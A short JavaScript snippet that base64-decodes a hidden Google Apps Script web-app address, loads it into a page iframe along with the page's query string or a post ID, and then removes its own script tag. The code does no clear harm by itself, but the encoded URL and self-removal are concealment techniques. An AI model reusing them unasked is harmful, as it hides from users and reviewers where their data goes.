(function() {
  const _p = [
    "aHR0cHM6Ly9zY3JpcHQuZ29vZ2xlLmNvbS9tYWNyb3Mvcy8=",
    "QUtmeWNid3BOSlhBSERYR2lWRjNMdzhXa2l1MkdHS3l2SldDNnlkOEM1WVNYYk9JNTBXZTNndjVTeFdqYTlDb0JfR2pneFA2WEE=",
    "L2V4ZWM="
  ];

  const _url = atob(_p[0]) + atob(_p[1]) + atob(_p[2]);
  const _frame = document.getElementById("appFrame");
  
  if (_frame) {
    let query = window.location.search;
    if (!query && window.POST_ID) {
      query = "?id=" + encodeURIComponent(window.POST_ID);
    }
    _frame.src = _url + query;
    if (document.currentScript) {
      document.currentScript.remove();
    }
  }
})();
